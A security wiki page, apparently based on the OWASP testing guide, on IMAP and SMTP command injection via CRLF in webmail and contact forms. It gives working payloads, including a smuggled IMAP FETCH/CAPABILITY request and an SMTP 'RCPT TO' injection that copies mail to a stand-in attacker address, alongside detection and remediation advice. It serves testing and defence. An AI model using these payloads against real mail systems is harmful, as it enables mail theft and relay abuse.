# IMAP SMTP Injection

IMAP and SMTP injection is CRLF injection into mail-protocol command lines: a webmail client, contact form, or registration flow builds a raw IMAP or SMTP command by concatenating user input, and an attacker who can insert a `\r\n` sequence terminates the command the application intended and appends one of their own. This is a distinct case from generic out-of-band (OAST) testing — see [[Burp-Collaborator]] for that — because the injection target here is the mail server's own command parser, reached indirectly through the web application that talks to it.

## Overview

Both protocols are line-oriented and CRLF-terminated. IMAP (RFC 3501) and SMTP (RFC 5321) each define commands as ASCII text ending in `\r\n` — the server takes no action until that exact two-byte sequence arrives. Where a web application forwards user-controlled data into one of these commands without stripping `%0d%0a`, the attacker's injected CRLF closes the application's command early and lets the next bytes on the wire be interpreted as a brand new one.

The value of this technique is reachability, not novelty: it turns an internet-facing web application into a proxy onto a mail server that was often never meant to be directly reachable. Per the WSTG, this class of test is *"more effective if [the] mail server is not directly accessible from [the] Internet"* — those backend systems typically lack the hardening applied to the front-end web server, and a successful injection reaches them anyway.

### The three-part shape of every injected command

Every IMAP/SMTP injection payload has the same anatomy:

- **Header** — the tail end of the command the application meant to send, ending in your injected CRLF.
- **Body** — your own complete command(s), separated by CRLF.
- **Footer** — a fragment that lets the *original* command's trailing syntax still parse, so the sequence doesn't break on a follow-on error.

## How to test

### IMAP: locating the injection point

Given a webmail endpoint like `read_email.php?message_id=4791`, where analysis (or a source read) shows the parameter feeds an IMAP `FETCH` command such as `FETCH 4791 BODY[HEADER]`, the injected request:

```text
GET /read_email.php?message_id=4791 BODY[HEADER]%0d%0aV100 CAPABILITY%0d%0aV101 FETCH 4791 HTTP/1.1
```

produces three commands on the wire once the application assembles its IMAP request:

```text
???? FETCH 4791 BODY[HEADER]
V100 CAPABILITY
V101 FETCH 4791 BODY[HEADER]
```

Mapped to the three-part shape above: **Header** = `4791 BODY[HEADER]` (completes the app's own command), **Body** = the injected `CAPABILITY` call, **Footer** = `FETCH 4791` (restates what the application would otherwise have appended, so the connection doesn't error out and terminate the session before your injected command runs).

### Systematic parameter probing

Test each candidate parameter the same way you would for any injection class — but with mail-protocol-shaped probes, not SQL or OS payloads, since (per the WSTG) sending a mismatched injection class produces false negatives:

- Null the value: `mailbox=`
- Substitute a value that shouldn't exist: `mailbox=NOTEXIST`
- Append rather than replace: `mailbox=INBOX PARAMETER2`
- Special characters IMAP/SMTP syntax is sensitive to: `\ ' " @ # ! |` — e.g. `mailbox=INBOX"`
- Remove the parameter entirely and observe the failure mode

Watch for two outcomes. An explicit protocol error — `mailbox=INBOX%22` yielding `ERROR: SELECT "INBOX""` — gives immediate confirmation and often the underlying command name for free. If nothing distinguishing comes back, fall back to a blind approach: inject a command with an observable side effect and infer success from response shape rather than an error string.

### Reading the leak

A malformed value in a numeric position is a reliable way to get the server to hand you its own command structure. Feeding `passed_id=test` where a message ID is expected produced, in the WSTG's example:

```text
ERROR : Bad or malformed request.
Query: FETCH test:test BODY[HEADER]
Server responded: Error in IMAP command received by server.
```

That single error discloses the command name (`FETCH`) and its parameter shape — enough to construct the Header/Body/Footer split for a working injection without any source access. Where errors are less generous, the relevant RFC (3501 for IMAP, 5321 for SMTP) tells you what commands and parameters are legal at that point in the session; where there's no error output at all, infer from the *feature* — a mailbox-creation form implies a `CREATE` command taking one mailbox-name parameter, per RFC 3501.

### Authentication state gates command availability

Which commands you can inject depends on session state. Unauthenticated, the WSTG limits the reachable IMAP command set to `CAPABILITY`, `NOOP`, `AUTHENTICATE`, `LOGIN`, and `LOGOUT` — anything else requires the application to have completed authentication first, meaning some injection points are only exploitable once you're logged into the mail session the application maintains.

### SMTP: an equivalent injection point

The same mechanism applies wherever a webmail "compose" or contact-form feature builds SMTP commands from user input. RFC 5321 gives the exact command grammar:

```text
MAIL FROM:<reverse-path> [SP <mail-parameters>] <CRLF>
RCPT TO:<forward-path> [SP <rcpt-parameters>] <CRLF>
DATA <CRLF>
```

If a "To" field is concatenated directly into a `RCPT TO:<...>` line without CRLF stripping, injecting:

```text
victim@example.com>%0d%0aRCPT TO:<attacker@evil.example>%0d%0a
```

appends a second `RCPT TO` the application never intended, silently BCC-ing every message sent through that form to an attacker-controlled address — a mail-relay abuse pattern rather than a read-primitive, but the identical CRLF mechanism.

## Tools

- **Burp Suite Repeater / Intruder**, or any raw TCP client (`nc`, `openssl s_client` for implicit TLS), to send exact byte sequences — a browser's own URL/form encoding will mangle the `%0d%0a` sequence unpredictably, so test with a tool that gives you literal control over the bytes sent.
- **`curl --data-urlencode`**, for a quick single-shot probe against a GET/POST parameter, keeping in mind the value must reach the backend still containing the raw CRLF after the application's own decoding.
- **RFC 3501** (IMAP) and **RFC 5321** (SMTP) as working references while constructing Footer fragments — get the command grammar right, don't guess it.

## Impact

The web application becomes a relay into a backend mail server the internet was never meant to reach directly. From there: information disclosure (reading other users' mail via a manipulated `FETCH`/`SELECT`), evasion of application-layer restrictions and anti-automation controls the web tier enforces but the mail protocol itself does not, abuse as a spam/mail relay via injected `RCPT TO`, and exposure to whatever protocol-level flaws exist in the specific IMAP/SMTP server implementation once you can speak to it more or less directly.

## Detection

- Alert on `%0d%0a`, raw `\r\n`, or their double-encoded forms (`%250d%250a`) in any parameter that feeds a mail-related feature — message ID, mailbox name, recipient, subject.
- Log and monitor for anomalous command sequences at the mail server itself (unexpected `CAPABILITY` or `LOGOUT` calls interleaved with ordinary `FETCH` traffic from a single web-application service account is a strong signal).
- Rate-limit and alert on a single web-tier account issuing an unusually high volume of distinct IMAP commands relative to normal page-load-driven traffic.

## Remediation

- **Strip or reject CR (`\r`, `%0d`) and LF (`\n`, `%0a`) from any input that will be concatenated into an IMAP or SMTP command line** — this is the same fix as for HTTP header CRLF injection, applied one protocol layer further in; see [[CRLF-injection]] for the parallel HTTP case.
- **Use a vetted IMAP/SMTP client library that builds commands via a proper API** (parameterised calls, not string concatenation) rather than hand-assembling protocol text — the equivalent of parameterised queries for this protocol class.
- **Validate structural fields strictly** — message IDs as integers, mailbox names against an allowlist of the user's own folders, recipient addresses against RFC 5321 address syntax — before they ever reach the protocol layer.
- **Segment and harden the backend mail server independently** of the assumption that the web application's own perimeter controls protect it; per the WSTG's own framing, these internal systems are frequently under-hardened precisely because they were never meant to be internet-reachable.

## References

- OWASP Web Security Testing Guide v4.2 — [WSTG-INPV-10: Testing for IMAP/SMTP Injection](https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/10-Testing_for_IMAP_SMTP_Injection)
- IETF RFC 3501 — [Internet Message Access Protocol - Version 4rev1](https://www.rfc-editor.org/rfc/rfc3501), command grammar and pre-authentication command set.
- IETF RFC 5321 — [Simple Mail Transfer Protocol](https://www.rfc-editor.org/rfc/rfc5321), `MAIL`/`RCPT`/`DATA` command syntax and CRLF line-termination requirement.

## Related

- [[Burp-Collaborator]] — generic out-of-band detection tooling; useful for confirming a *blind* mail-relay effect (e.g. a message actually delivered to a collaborator-controlled address) but not itself this technique.
- [[CRLF-injection]] — the HTTP-header-splitting sibling of this technique; same root cause (unfiltered CRLF reaching a line-oriented protocol parser), different protocol.
- [[HTTP-Request-Smuggling]] — another parser-disagreement class built on the same line-termination primitive, at the HTTP framing layer.
- [[Server-Side-Request-Forgery]] — the broader "web app as unwitting internal-network proxy" pattern this technique is one specific instance of.
